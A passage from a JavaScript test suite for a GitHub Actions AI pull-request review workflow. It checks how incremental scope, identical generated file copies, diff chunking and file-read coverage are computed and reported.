    executable: Object.keys(added).concat(sources),
  });
  assert.equal(
    identical,
    `${pairs.k[1](1)}\t${pairs.k[1](2)}\n${pairs.p[1](1)}\t${pairs.p[1](2)}\n`,
    job.name,
  );
  assert.match(out, /^copies=2$/mu, job.name);
});

// A push like claude-code-plugins#12767's: 21 files changed since the last
// review, most of them identical copies, while the whole pull request holds
// more copies than the push. Here 19 of the 21 are executable hook copies the
// base branch declares of one source. The scope, full-diff, split, compose and
// extract steps run in order on one git fixture of a base, a reviewed head and
// a pushed head.
function incrementalCopiesFixture() {
  const { dir, origin } = originRepo("pr-review-cli-incremental-copies-");
  const copy = (name) => `plugins/${name}/hooks/hook-utils.sh`;
  const copies = Array.from({ length: 19 }, (_, i) =>
    copy(`p${String(i).padStart(2, "0")}`),
  );
  const executable = [
    "lib/hook-utils.sh",
    "lib/other.sh",
    ...copies,
    copy("x"),
    copy("y"),
  ];
  // Each commit writes the files given, from the base's tree.
  const commit = (parent, files) => {
    if (parent) git(origin, "checkout", "--quiet", "--detach", parent);
    for (const [file, text] of Object.entries(files))
      writeAt(origin, file, text);
    git(origin, "add", "-A");
    git(origin, "update-index", "--chmod=+x", ...executable);
    git(origin, "commit", "--quiet", "-m", "c");
    const sha = git(origin, "rev-parse", "HEAD");
    // A branch per commit, so a clone holds it.
    if (parent) git(origin, "branch", `c-${sha}`, sha);
    return sha;
  };
  const tree = (version, overrides = {}) => ({
    "lib/hook-utils.sh": `${version}\n`,
    "lib/other.sh": `other ${version}\n`,
    ...Object.fromEntries(copies.map((p) => [p, `# GENERATED\n${version}\n`])),
    [copy("x")]: `# GENERATED other\n${version}\n`,
    [copy("y")]: `# GENERATED other\n${version}\n`,
    "src/a.js": `a ${version}\n`,
    ...overrides,
  });
  const base = commit("", {
    ...tree("v1"),
    "scripts/shared-copies.txt": `${[
      ...copies.map((p) => `lib/hook-utils.sh ${p}`),
      `lib/other.sh ${copy("x")}`,
      `lib/other.sh ${copy("y")}`,
    ].join("\n")}\n`,
  });
  const clone = () => {
    const work = path.join(dir, `work-${fs.readdirSync(dir).length}`);
    git(dir, "clone", "--quiet", "--no-checkout", origin, work);
    return work;
  };
  // The compare API's view of a push: each file changed since the reviewed
  // head, with git's own patch from the first hunk on.
  const since = (last, head) =>
    git(origin, "diff", "--name-status", "--no-renames", last, head)
      .split("\n")
      .map((line) => {
        const [status, filename] = line.split("\t");
        const patch = git(origin, "diff", last, head, "--", filename);
        return {
          filename,
          status: { M: "modified", A: "added" }[status],
          patch: patch.slice(patch.indexOf("@@")),
          changes: 2,
        };
      });
  const prFiles = (head) =>
    git(origin, "diff", "--name-status", "--no-renames", base, head)
      .split("\n")
      .map((line) => {
        const [status, filename] = line.split("\t");
        return { filename, status: { M: "modified", A: "added" }[status] };
      });
  return { dir, base, commit, tree, copy, copies, clone, since, prFiles };
}

// Runs one leg's scope, full-diff, split and compose steps for a push from
// last to head, then its extract step on a review that read `filesRead`.
async function incrementalReview(
  fixture,
  job,
  last,
  head,
  filesRead,
  change = {},
) {
  const work = fixture.clone();
  const scopeStep = step(job, "scope");
  const fullDiff = step(job, "full-diff");
  const compares = {
    [`main...${head}`]: { merge_base_commit: { sha: fixture.base } },
    [`main...${last}`]: { merge_base_commit: { sha: fixture.base } },
    [`${last}...${head}`]: {
      status: "ahead",
      files: fixture.since(last, head),
    },
  };
  const prFiles = fixture.prFiles(head);
  const github = {
    hook: { after: () => {}, error: () => {}, wrap: () => {} },
    paginate: async (fn) => fn(),
    graphql: async (_query, { cursor }) =>
      pullRequestPage(
        {
          head,
          changedFiles: prFiles.length,
          comments: [
            {
              id: 41,
              user: { login: "github-actions[bot]" },
              body: `<!-- claude-lane-reviewed-head lane=claude-review sha=${last} -->\n<!-- claude-lane-reviewed-base ref=main merge-base=${fixture.base} caller=.github/workflows/review.yml -->\n**claude-review** reviewed it.`,
            },
          ],
        },
        cursor,
      ),
    rest: {
      pulls: {
        listFiles: () => prFiles,
      },
      repos: {
        compareCommitsWithBasehead: async ({ basehead }) => {
          assert.ok(basehead in compares, basehead);
          return { data: compares[basehead] };
        },
      },
    },
  };
  const scope = {};
  const values = {
    GITHUB_WORKFLOW_REF: "o/r/.github/workflows/review.yml@refs/pull/7/merge",
    LANE: "claude-review",
    INCREMENTAL: "true",
    DOCS_ONLY_PATHS: "",
    EVENT_ACTION: "synchronize",
    PR_NUMBER: "7",
    HEAD_SHA: head,
    BASE_REF: "main",
    DIFF_FILE: scopeStep.env.DIFF_FILE,
    FILE_LIST: scopeStep.env.FILE_LIST,
    DATA_LIST: scopeStep.env.DATA_LIST,
    HOLD_PATHS: "",
    GENERATED_DATA: "",
    GIT_TOKEN: "test-token",
    GITHUB_SERVER_URL: "https://github.invalid",
    RUNNER_TEMP: work,
  };
  await runActionStep(
    scopeStep,
    values,
    {
      require,
      github,
      context: { repo: { owner: "o", repo: "r" } },
      core: {
        setSecret: () => {},
        setOutput: (k, v) => {
          scope[k] = v;
        },
        info: () => {},
        warning: (message) => assert.fail(message),
      },
    },
    work,
  );
  assert.equal(scope.scope, "incremental", job.name);
  // The full-diff step, with the scope step's outputs as the workflow wires them.
  const output = `${work}.full-diff.out`;
  const run = spawnSync("bash", bashArgs(fullDiff), {
    cwd: work,
    encoding: "utf8",
    env: {
      PATH: process.env.PATH,
      HOME: fixture.dir,
      GH_TOKEN: "test-token",
      GITHUB_SERVER_URL: "https://github.invalid",
      GITHUB_OUTPUT: output,
      MERGE_BASE: scope["merge-base"],
      HEAD_SHA: head,
      DIFF_FILE: fullDiff.env.DIFF_FILE,
      FILE_LIST: fullDiff.env.FILE_LIST,
      HOLD_PATHS: "",
      SENSITIVE_PATHS: workflow.env.SENSITIVE_PATHS,
      GENERATED_COPIES: "scripts/shared-copies.txt",
      SCOPE: scope.scope,
      SINCE: scope.since,
      SCOPE_LIST: scopeStep.env.FILE_LIST,
      ...change,
    },
  });
  assert.equal(run.status, 0, run.stderr);
  assert.equal(
    fullDiff.env.SCOPE,
    `\${{ steps.scope.outputs.scope }}`,
    job.name,
  );
  assert.equal(
    fullDiff.env.SINCE,
    `\${{ steps.scope.outputs.since }}`,
    job.name,
  );
  assert.equal(fullDiff.env.SCOPE_LIST, scopeStep.env.FILE_LIST, job.name);
  const full = fs.readFileSync(output, "utf8");
  const copies = /^copies=(.*)$/mu.exec(full)?.[1];
  const identicalFile = path.join(work, ".claude-lane/identical.txt");
  const identical = fs.existsSync(identicalFile)
    ? fs.readFileSync(identicalFile, "utf8")
    : undefined;
  const splitStep = step(job, "split");
  const splitOut = `${work}.split.out`;
  fs.writeFileSync(splitOut, "");
  const cut = spawnSync("bash", bashArgs(splitStep), {
    cwd: work,
    encoding: "utf8",
    env: {
      PATH: process.env.PATH,
      GITHUB_OUTPUT: splitOut,
      ...workflow.env,
      SOURCE: path.join(fixture.dir, "no-source"),
      SCOPE_DIFF: ".claude-lane/incremental.diff",
      SCOPE_BYTES: scope.bytes,
      CHUNK_DIR: splitStep.env.CHUNK_DIR,
      READ_BUDGET: workflow.env.READ_BUDGET,
      MAX_CHUNKS: workflow.env.MAX_CHUNKS,
      SCOPE: scope.scope,
      COPIES: copies,
    },
  });
  assert.equal(cut.status, 0, cut.stderr);
  const chunks = /^chunks=(.*)$/mu.exec(fs.readFileSync(splitOut, "utf8"))?.[1];
  const prompt = fs.readFileSync(
    (
      await composeOutputs(
        {
          SCOPE: scope.scope,
          COPIES: copies,
          CHUNKS: chunks,
          SCOPE_NOTE: scope.note,
        },
        job,
      )
    )["prompt-file"],
    "utf8",
  );
  const extracted = await extract(
    {
      structured: JSON.stringify({
        findings: 0,
        files_read: filesRead,
        summary: "S",
        comments: [],
      }),
    },
    {
      SCOPE: scope.scope,
      FULL_DIFF: "",
      SCOPE_FILES: scope.files,
      SCOPE_DIFF: path.join(work, ".claude-lane/incremental.diff"),
      SCOPE_BYTES: scope.bytes,
      CHUNKS: chunks,
      COPIES: copies,
    },
    job,
  );
  return {
    scope,
    full,
    stdout: run.stdout,
    copies,
    identical,
    prompt,
    coverage: JSON.parse(extracted.review).coverage,
  };
}

test("an incremental review counts the declared copies in its scope as read, in every leg", async () => {
  const fixture = incrementalCopiesFixture();
  const { tree, copy, copies } = fixture;
  // The reviewed head changed every file; the push changes the source, the
  // 19 copies and src/a.js again: 21 files, 3 of them distinct. x and y, the
  // other source's identical copies, are out of the push's scope.
  const last = fixture.commit(fixture.base, tree("v2"));
  const head = fixture.commit(
    last,
    tree("v3", {
      "lib/other.sh": "other v2\n",
      [copy("x")]: "# GENERATED other\nv2\n",
      [copy("y")]: "# GENERATED other\nv2\n",
    }),
  );
  const job = key;
  const review = await incrementalReview(fixture, job, last, head, 3);
  // 3 distinct files read and 18 copies counted: 21 of 21.
  assert.deepEqual(review.coverage, { read: 21, changed: 21 }, job.name);
  assert.equal(review.scope.files, "21", job.name);
  assert.equal(review.copies, "18", job.name);
  assert.equal(review.identical, `${copies.join("\t")}\n`, job.name);
  assert.match(
    review.prompt,
    /^IDENTICAL FILES: each line of \.claude-lane\/identical\.txt /mu,
    job.name,
  );
  assert.match(
    review.prompt,
    /count the first path in files_read like any other\nfile, never its copies/u,
    job.name,
  );
  // A review that read one distinct file fewer stays partial.
  assert.deepEqual(
    (await incrementalReview(fixture, job, last, head, 2)).coverage,
    { read: 20, changed: 21 },
    job.name,
  );
});

test("an incremental review groups only copies in its scope whose change since the review is identical, in every leg", async () => {
  const fixture = incrementalCopiesFixture();
  const { tree, copy, copies } = fixture;
  // At the reviewed head p05 differed from its group, and x already had the
  // push's content; y, x's one mate, changes alone. Every copy's whole change
  // from the base is identical to its group's.
  const stale = copies[5];
  const last = fixture.commit(
    fixture.base,
    tree("v2", {
      "lib/other.sh": "other v3\n",
      [stale]: "# GENERATED\nstale\n",
      [copy("x")]: "# GENERATED other\nv3\n",
    }),
  );
  const head = fixture.commit(last, tree("v3"));
  const job = key;
  // In scope: the source, src/a.js, the 19 copies and y.
  const review = await incrementalReview(fixture, job, last, head, 3);
  assert.equal(review.scope.files, "22", job.name);
  assert.equal(review.copies, "17", job.name);
  assert.equal(
    review.identical,
    `${copies.filter((p) => p !== stale).join("\t")}\n`,
    job.name,
  );
  // p05 and y are read at their own paths: 5 distinct files.
  assert.deepEqual(review.coverage, { read: 20, changed: 22 }, job.name);
  assert.deepEqual(
    (await incrementalReview(fixture, job, last, head, 5)).coverage,
    { read: 22, changed: 22 },
    job.name,
  );
  // A reviewed head the job cannot fetch groups nothing, with a warning.
  const unfetched = await incrementalReview(fixture, job, last, head, 3, {
    SINCE: "f".repeat(40),
  });
  assert.equal(unfetched.copies, "0", job.name);
  assert.equal(unfetched.identical, undefined, job.name);
  assert.match(unfetched.full, /^written=true$/mu, job.name);
  assert.match(unfetched.stdout, /^::warning::/mu, job.name);
  assert.doesNotMatch(unfetched.prompt, /IDENTICAL FILES/u, job.name);
  assert.deepEqual(unfetched.coverage, { read: 3, changed: 22 }, job.name);
});

test("the prompt names the identical files only for a review that holds them once", async () => {
  const line =
    /^IDENTICAL FILES: each line of \.claude-lane\/identical\.txt /mu;
  assert.match(await compose({ COPIES: "8", SCOPE: "whole" }), line);
  assert.match(await compose({ COPIES: "8", SCOPE: "incremental" }), line);
  assert.match(
    await compose({ COPIES: "8", SCOPE: "whole" }),
    /count the first path in files_read like any other\nfile, never its copies/u,
  );
  assert.match(
    await compose({ COPIES: "8", SCOPE: "whole" }),
    /^each copy's path, and report a copy whose path changes what its content does\.$/mu,
  );
  // Chunks the split step left the copies out of: every chunk's prompt says so.
  const chunked = await composeOutputs({
    COPIES: "8",
    EXCLUDED: "8",
    SCOPE: "whole",
    CHUNKS: "2",
    CHUNK_FILES: "10,9",
  });
  for (const file of [chunked["prompt-file"], promptFile(chunked, 2)]) {
    const text = fs.readFileSync(file, "utf8");
    assert.match(text, line);
    assert.match(
      text,
      /^The job left the copies out of every chunk and counts them as read\. Each first path is an ordinary file of\nits chunk: read its whole change and count it in files_read like any other file\.$/mu,
    );
    assert.doesNotMatch(text, /skip its copies/u);
  }
  const chunkedIncremental = await composeOutputs({
    COPIES: "8",
    EXCLUDED: "8",
    SCOPE: "incremental",
    CHUNKS: "2",
    CHUNK_FILES: "10,9",
  });
  assert.match(
    fs.readFileSync(promptFile(chunkedIncremental, 2), "utf8"),
    line,
  );
  for (const env of [
    { COPIES: "0", SCOPE: "whole" },
    { COPIES: "", SCOPE: "whole" },
    { COPIES: "8x", SCOPE: "whole" },
    { COPIES: "8", SCOPE: "whole", CHUNKS: "2", CHUNK_FILES: "10,9" },
    { COPIES: "8", SCOPE: "incremental", CHUNKS: "2", CHUNK_FILES: "10,9" },
    {
      COPIES: "8",
      EXCLUDED: "0",
      SCOPE: "whole",
      CHUNKS: "2",
      CHUNK_FILES: "10,9",
    },
    {
      COPIES: "8",
      EXCLUDED: "0",
      SCOPE: "incremental",
      CHUNKS: "2",
      CHUNK_FILES: "10,9",
    },
  ]) {
    const outputs = await composeOutputs(env);
    for (const file of [outputs["prompt-file"], promptFile(outputs, 2)].filter(
      Boolean,
    )) {
      assert.doesNotMatch(
        fs.readFileSync(file, "utf8"),
        line,
        JSON.stringify(env),
      );
    }
  }
});

test("the copies count as read in one review, and coverage stays partial below the files in scope", async () => {
  const review = (files_read) =>
    JSON.stringify({ findings: 0, files_read, summary: "S", comments: [] });
  const coverage = async (files_read, env) =>
    JSON.parse(
      (
        await extract(
          { structured: review(files_read) },
          { WHOLE_FILES: "19", ...env },
        )
      ).review,
    ).coverage;
  assert.deepEqual(await coverage(11, { COPIES: "8" }), {
    read: 19,
    changed: 19,
  });
  assert.deepEqual(await coverage(10, { COPIES: "8" }), {
    read: 18,
    changed: 19,
  });
  // An overclaim is capped before the copies are added.
  assert.deepEqual(await coverage(19, { COPIES: "8" }), {
    read: 19,
    changed: 19,
  });
  // An incremental review counts the copies against its own scope.
  const incremental = {
    SCOPE: "incremental",
    FULL_DIFF: "",
    SCOPE_FILES: "19",
  };
  assert.deepEqual(await coverage(11, { ...incremental, COPIES: "8" }), {
    read: 19,
    changed: 19,
  });
  // No well-formed count below the files in scope: no credit.
  for (const env of [
    {},
    { COPIES: "" },
    { COPIES: "8x" },
    { COPIES: "19" },
    { ...incremental, COPIES: "19" },
  ]) {
    assert.deepEqual(
      await coverage(11, env),
      { read: 11, changed: 19 },
      JSON.stringify(env),
    );
  }
  // A chunked review gets credit only when its chunks hold exactly the
  // files but the copies, which the split step left out.
  const good = { findings: 0, files_read: 1, summary: "S", comments: [] };
  const chunkedCoverage = async (env) =>
    JSON.parse((await extractChunks([good, good], env)).review).coverage;
  assert.deepEqual(await chunkedCoverage({ COPIES: "2" }), {
    read: 2,
    changed: 4,
  });
  assert.deepEqual(
    await chunkedCoverage({ COPIES: "2", EXCLUDED: "2", CHUNK_FILES: "1,1" }),
    { read: 4, changed: 4 },
  );
  const chunkedIncremental = {
    SCOPE: "incremental",
    FULL_DIFF: "",
    SCOPE_FILES: "4",
  };
  assert.deepEqual(
    await chunkedCoverage({
      ...chunkedIncremental,
      COPIES: "2",
      EXCLUDED: "2",
      CHUNK_FILES: "1,1",
    }),
    { read: 4, changed: 4 },
  );
  for (const env of [
    { COPIES: "2", EXCLUDED: "0", CHUNK_FILES: "1,1" },
    { COPIES: "2", EXCLUDED: "2", CHUNK_FILES: "2,1" },
    { ...chunkedIncremental, COPIES: "2", EXCLUDED: "0", CHUNK_FILES: "1,1" },
    { ...chunkedIncremental, COPIES: "2", EXCLUDED: "2", CHUNK_FILES: "2,1" },
  ]) {
    assert.equal((await chunkedCoverage(env)).read, 2, JSON.stringify(env));
  }
});

test("the full-diff step fails when git diff fails inside its pipe", () => {
  const dir = makeTemporaryDirectory("pr-review-cli-pipefail-");
  const bin = path.join(dir, "bin");
  fs.mkdirSync(bin);
  fs.writeFileSync(
    path.join(bin, "git"),
    '#!/usr/bin/env bash\n[ "$1" = diff ] && exit 128\nexit 0\n',
    { mode: 0o755 },
  );
  const output = path.join(dir, "out");
  fs.writeFileSync(output, "");
  const result = spawnSync("bash", bashArgs(step(key, "full-diff")), {
    cwd: dir,
    encoding: "utf8",
    env: {
      PATH: `${bin}:${process.env.PATH}`,
      GH_TOKEN: "t",
      MERGE_BASE: "b".repeat(40),
      HEAD_SHA: "a".repeat(40),
      DIFF_FILE: ".claude-lane/pr.diff",
      FILE_LIST: ".claude-lane/files.txt",
      GITHUB_OUTPUT: output,
      GITHUB_SERVER_URL: "https://github.com",
    },
  });
  assert.notEqual(result.status, 0);
  assert.doesNotMatch(fs.readFileSync(output, "utf8"), /written=true/u);
});

// A diff in scope over one review's read budget is reviewed in chunks of
// whole files, one model step each, and only every chunk's verdict together
// is a complete review.

// Runs the split step in a fresh checkout with a stand-in for split-diff.py
// that writes the chunks the real one would for the fixture: two files, then
// one. The legs' split steps are one step by construction (the subscription
// and fallback jobs repeat the key job's steps, asserted above), so the key
// job's stands for all three.
function split(env = {}, prepare = () => {}) {
  const dir = makeTemporaryDirectory("pr-review-cli-split-");
  const source = path.join(dir, "source");
  const script = path.join(source, ".github/scripts/pr-review-main");
  fs.mkdirSync(script, { recursive: true });
  fs.writeFileSync(
    path.join(script, "split-diff.py"),
    [
      "import sys",
      "from pathlib import Path",
      "patch, out = sys.argv[1], Path(sys.argv[2])",
      "if Path(sys.argv[1]).read_text().startswith('TOO LARGE'): sys.exit(3)",
      "(out / 'chunk-1.patch').write_text('diff --git a/a b/a\\n+1\\ndiff --git a/b b/b\\n+2\\n')",
      "(out / 'chunk-2.patch').write_text('diff --git a/c b/c\\n+3\\n')",
      "Path(sys.argv[5]).write_text('chunk 1 modified a\\n')",
      "",
    ].join("\n"),
  );
  const work = path.join(dir, "work");
  fs.mkdirSync(path.join(work, ".claude-lane"), { recursive: true });
  fs.writeFileSync(
    path.join(work, ".claude-lane/pr.diff"),
    "diff --git a/a b/a\n",
  );
  prepare(work);
  const output = path.join(dir, "out");
  fs.writeFileSync(output, "");
  const s = step(key, "split");
  const result = spawnSync("bash", bashArgs(s), {
    cwd: work,
    encoding: "utf8",
    env: {
      PATH: process.env.PATH,
      SOURCE: source,
      SCOPE_DIFF: ".claude-lane/pr.diff",
      SCOPE_BYTES: "700000",
      CHUNK_DIR: s.env.CHUNK_DIR,
      READ_BUDGET: workflow.env.READ_BUDGET,
      MAX_CHUNKS: workflow.env.MAX_CHUNKS,
      MAX_CHUNK_FILES: workflow.env.MAX_CHUNK_FILES,
      SCOPE: "whole",
      COPIES: "0",
      GITHUB_OUTPUT: output,
      ...env,
    },
  });
  return {
    status: result.status,
    out: fs.readFileSync(output, "utf8"),
    stdout: result.stdout,
    work,
  };
}

test("the split step cuts only a diff over the read budget or the file cap, counting each chunk's files", () => {
  const s = step(key, "split");
  assert.equal(workflow.env.READ_BUDGET, "300000");
  assert.match(
    stepSource(s),
    /splitter=\("\$SOURCE\/\.github\/scripts\/diff-chunking\/diff_chunking\.py" split\)\n\[\[ -f "\$\{splitter\[0\]\}" \]\] \|\| splitter=\("\$SOURCE\/\.github\/scripts\/pr-review-main\/split-diff\.py"\)\npython3 -I "\$\{splitter\[@\]\}" "\$input"/u,
  );
  assert.match(
    stepSource(s),
    /"\$CHUNK_DIR\/manifest\.txt" "\$READ_BUDGET" "\$MAX_CHUNK_FILES" 2>"\$CHUNK_DIR\/split-error\.txt" \|\| status=\$\?$/mu,
  );
  const cut = split();
  assert.equal(cut.status, 0);
  assert.match(cut.out, /^chunks=2$/mu);
  assert.match(cut.out, /^files=2,1$/mu);
  // A source with diff_chunking.py runs its `split` subcommand instead.
  const moduled = split({}, (work) => {
    const module = path.join(work, "../source/.github/scripts/diff-chunking");
    fs.mkdirSync(module, { recursive: true });
    fs.writeFileSync(
      path.join(module, "diff_chunking.py"),
      [
        "import sys",
        "from pathlib import Path",
        "assert sys.argv[1] == 'split', sys.argv",
        "out = Path(sys.argv[3])",
        "(out / 'chunk-1.patch').write_text('diff --git a/a b/a\\n+1\\n')",
        "Path(sys.argv[6]).write_text('chunk 1 modified a\\n')",
        "",
      ].join("\n"),
    );
  });
  assert.equal(moduled.status, 0);
  assert.match(moduled.out, /^chunks=1$/mu);
  assert.match(cut.out, /^excluded=0$/mu);
  // The notice names the distinct bytes on a split too: with no copies they
  // are the whole scope.
  assert.match(
    cut.stdout,
    /^::notice title=pr-review-cli chunks::chunks=2 bytes=700000 distinct-bytes=700000 files=2,1 excluded=0$/mu,
  );
  // Within the budget, more files than one review reads whole are cut too.
  const many = split({ SCOPE_BYTES: "1000" }, (work) =>
    fs.writeFileSync(
      path.join(work, ".claude-lane/pr.diff"),
      Array.from({ length: 41 }, (_, i) => `diff --git a/f${i} b/f${i}\n`).join(
        "",
      ),
    ),
  );
  assert.match(many.out, /^chunks=2$/mu);
  // When the files but the copies fit one review, it is one review, which
  // skips the copies, on a whole and an incremental review alike.
  const withCopies = (env) =>
    split({ SCOPE_BYTES: "1000", COPIES: "10", ...env }, (work) => {
      fs.writeFileSync(
        path.join(work, ".claude-lane/pr.diff"),
        Array.from(
          { length: 45 },
          (_, i) => `diff --git a/f${i} b/f${i}\n`,
        ).join(""),
      );
      fs.writeFileSync(
        path.join(work, ".claude-lane/identical.txt"),
        `${Array.from({ length: 11 }, (_, i) => `f${i}`).join("\t")}\n`,
      );
    });
  assert.equal(withCopies().out, "chunks=1\n");
  assert.equal(withCopies({ SCOPE: "incremental" }).out, "chunks=1\n");
  // A copies count that does not match the file leaves nothing out, and the
  // notice's distinct bytes are then the whole scope, never the measured
  // remainder.
  const mismatched = withCopies({ COPIES: "9" });
  assert.match(mismatched.out, /^excluded=0$/mu);
  assert.match(
    mismatched.stdout,
    /chunks::chunks=\d+ bytes=1000 distinct-bytes=1000 files=[\d,]+ excluded=0$/mu,
  );
  // A diff within the budget, or a size the job could not read, is one review.
  for (const bytes of ["300000", "", "x"]) {
    const one = split({ SCOPE_BYTES: bytes });
    assert.equal(one.out, "chunks=1\n", JSON.stringify(bytes));
    assert.equal(
      fs.existsSync(path.join(one.work, ".claude-lane/chunks")),
      false,
    );
  }
  // A refused split, or a diff path the head made a symlink, is one review,
  // which the extract step then calls partial for its size.
  assert.equal(
    split({}, (work) =>
      fs.writeFileSync(path.join(work, ".claude-lane/pr.diff"), "TOO LARGE"),
    ).out,
    "chunks=1\n",
  );
  const linked = split({}, (work) => {
    fs.rmSync(path.join(work, ".claude-lane/pr.diff"));
    fs.symlinkSync("/dev/null", path.join(work, ".claude-lane/pr.diff"));
  });
  assert.equal(linked.out, "chunks=1\n");
  // A chunk directory the head planted: one review, with a warning.
  const planted = split({}, (work) =>
    fs.mkdirSync(path.join(work, ".claude-lane/chunks")),
  );
  assert.equal(planted.status, 0);
  assert.equal(planted.out, "chunks=1\n");
});

// claude-code-plugins#12896: a whole diff too large for MAX_CHUNKS chunks
// whose files but the copies fit one review. It is one review of the diff
// without the copies, which credits them, and is complete when read whole.
test("a diff over every chunk whose files but the copies fit one review is one review of those files", async () => {
  const body = (n) => "+x\n".repeat(n);
  // f0 and its 36 copies at 40,000 bytes each, and 38 small distinct files.
  const diff = [
    ...Array.from(
      { length: 37 },
      (_, i) => `diff --git a/f${i} b/f${i}\n${body(13333)}`,
    ),
    ...Array.from(
      { length: 38 },
      (_, i) => `diff --git a/g${i} b/g${i}\n${body(10)}`,
    ),
  ].join("");
  const bytes = String(Buffer.byteLength(diff));
  assert.ok(Number(bytes) > 4 * 300000, bytes);
  const cut = split({ SCOPE_BYTES: bytes, COPIES: "36" }, (work) => {
    fs.writeFileSync(path.join(work, ".claude-lane/pr.diff"), diff);
    fs.writeFileSync(
      path.join(work, ".claude-lane/identical.txt"),
      `${Array.from({ length: 37 }, (_, i) => `f${i}`).join("\t")}\n`,
    );
  });
  assert.equal(cut.status, 0);
  const out = Object.fromEntries(
    cut.out
      .trim()
      .split("\n")
      .map((line) => line.split(/=(.*)/su).slice(0, 2)),
  );
  const distinct = fs.readFileSync(
    path.join(cut.work, ".claude-lane/chunks/distinct.diff"),
    "utf8",
  );
  assert.deepEqual(out, {
    chunks: "1",
    excluded: "36",
    "distinct-bytes": String(Buffer.byteLength(distinct)),
  });
  assert.ok(Buffer.byteLength(distinct) <= 300000);
  assert.deepEqual(
    [...distinct.matchAll(/^diff --git a\/(\S+) /gmu)].map((m) => m[1]),
    ["f0", ...Array.from({ length: 38 }, (_, i) => `g${i}`)],
  );
  // The one review reads the diff without the copies, and only then.
  const note = /^DISTINCT DIFF: .*\n.*\.claude-lane\/chunks\/distinct\.diff/mu;
  const prompt = await compose({
    COPIES: "36",
    EXCLUDED: out.excluded,
    SCOPE: "whole",
    CHUNKS: out.chunks,
  });
  assert.match(prompt, note);
  assert.doesNotMatch(prompt, /skip its copies/u);
  for (const env of [
    { COPIES: "36", EXCLUDED: "", SCOPE: "whole", CHUNKS: "1" },
    { COPIES: "36", EXCLUDED: "35", SCOPE: "whole", CHUNKS: "1" },
    { COPIES: "0", EXCLUDED: "0", SCOPE: "whole", CHUNKS: "1" },
    {
      COPIES: "36",
      EXCLUDED: "36",
      SCOPE: "whole",
      CHUNKS: "2",
      CHUNK_FILES: "20,19",
    },
  ]) {
    assert.doesNotMatch(await compose(env), note, JSON.stringify(env));
  }
  // Read whole: complete, with no over_budget, its size the diff it read.
  const coverage = async (env) =>
    JSON.parse(
      (
        await extract(
          {
            structured: JSON.stringify({
              findings: 0,
              files_read: 39,
              summary: "S",
              comments: [],
            }),
          },
          {
            WHOLE_FILES: "75",
            SCOPE_BYTES: bytes,
            COPIES: "36",
            EXCLUDED: out.excluded,
            DISTINCT_BYTES: out["distinct-bytes"],
            ...env,
          },
        )
      ).review,
    ).coverage;
  assert.deepEqual(await coverage({}), { read: 75, changed: 75 });
  // Without the split step's distinct diff, the whole diff's size counts.
  for (const env of [
    { EXCLUDED: "" },
    { EXCLUDED: "35" },
    { DISTINCT_BYTES: "" },
    { DISTINCT_BYTES: "1e5" },
  ]) {
    assert.equal(
      (await coverage(env)).over_budget,
      Number(bytes),
      JSON.stringify(env),
    );
  }
  assert.equal(
    (await coverage({ DISTINCT_BYTES: "300001" })).over_budget,
    300001,
  );
});

// A split-diff.py that ignores the file cap (an older claude-code-plugins
// tip) must not leave a chunk too large to read whole.
test("a chunk over the file cap reviews unsplit, and two sections of one file count once", () => {
  const standIn = (chunk1) => (work) =>
    fs.writeFileSync(
      path.join(
        work,
        "..",
        "source/.github/scripts/pr-review-main/split-diff.py",
      ),
      [
        "import sys",
        "from pathlib import Path",
        "out = Path(sys.argv[2])",
        `(out / 'chunk-1.patch').write_text(${JSON.stringify(chunk1)})`,
        "(out / 'chunk-2.patch').write_text('diff --git a/c b/c\\n+3\\n')",
        "",
      ].join("\n"),
    );
  const headers = (n) =>
    Array.from(
      { length: n },
      (_, i) => `diff --git a/f${i} b/f${i}\n+${i}\n`,
    ).join("");
  const cap = Number(workflow.env.MAX_CHUNK_FILES);
  assert.equal(split({}, standIn(headers(cap + 1))).out, "chunks=1\n");
  assert.match(
    split({}, standIn(headers(cap))).out,
    new RegExp(`^files=${cap},1$`, "mu"),
  );
  // A type change is two sections of one file: one file, as git counts it.
  assert.match(
    split({}, standIn("diff --git a/l b/l\n-x\ndiff --git a/l b/l\n+y\n")).out,
    /^files=1,1$/mu,
  );
});

// A split refused for file count (split-diff.py's TooLarge, a planted chunk
// directory, a chunk over the cap) leaves one review of more files than it
// reads whole: partial, past the copies it skips.
test("one review of more files that are not copies than the cap is partial", async () => {
  const cap = Number(workflow.env.MAX_CHUNK_FILES);
  const coverage = async (files_read, env) =>
    JSON.parse(
      (
        await extract(
          {
            structured: JSON.stringify({
              findings: 0,
              files_read,
              summary: "S",
              comments: [],
            }),
          },
          env,
        )
      ).review,
    ).coverage;
  assert.deepEqual(await coverage(170, { WHOLE_FILES: "170" }), {
    read: 170,
    changed: 170,
    over_files: 170,
  });
  assert.deepEqual(await coverage(cap, { WHOLE_FILES: String(cap) }), {
    read: cap,
    changed: cap,
  });
  // The copies one whole review skips do not count against the cap.
  assert.deepEqual(
    await coverage(35, { WHOLE_FILES: String(cap + 5), COPIES: "10" }),
    { read: cap + 5, changed: cap + 5 },
  );
  assert.deepEqual(
    await coverage(41, { WHOLE_FILES: String(cap + 5), COPIES: "4" }),
    { read: cap + 5, changed: cap + 5, over_files: cap + 1 },
  );
  // An incremental review counts its own scope, past the copies in it.
  const incremental = {
    SCOPE: "incremental",
    FULL_DIFF: "",
    SCOPE_FILES: String(cap + 1),
  };
  assert.deepEqual(await coverage(cap + 1, { ...incremental, COPIES: "0" }), {
    read: cap + 1,
    changed: cap + 1,
    over_files: cap + 1,
  });
  assert.deepEqual(await coverage(cap + 1, { ...incremental, COPIES: "10" }), {
    read: cap + 1,
    changed: cap + 1,
  });
  // A chunked review is never over the cap here: the split step checked it.
  const good = { findings: 0, files_read: 2, summary: "S", comments: [] };
  assert.deepEqual(
    JSON.parse(
      (
        await extractChunks([good, good], {
          CHUNK_FILES: `${cap},${cap}`,
          WHOLE_FILES: String(2 * cap),
        })
      ).review,
    ).coverage,
    { read: 4, changed: 2 * cap },
  );
  // A cap the job cannot read checks nothing: incomplete.
  for (const bad of ["", "0", "40x"]) {
    const outputs = await extract(
      {
        structured: JSON.stringify({
          findings: 0,
          files_read: 1,
          summary: "S",
          comments: [],
        }),
      },
      { MAX_CHUNK_FILES: bad },
    );
    assert.match(outputs.verdict, /files one review reads whole/u, bad);
  }
});

// claude-code-plugins#12052's shape: over 150 small added files, some of them
// byte-identical across eval cases. The full-diff step groups the added
// copies, the split step leaves them out and cuts the rest at
// MAX_CHUNK_FILES, and a review that reads every file of every chunk is
// complete.
test("a diff of many small added files, some identical, is chunked without its copies and read whole", async () => {
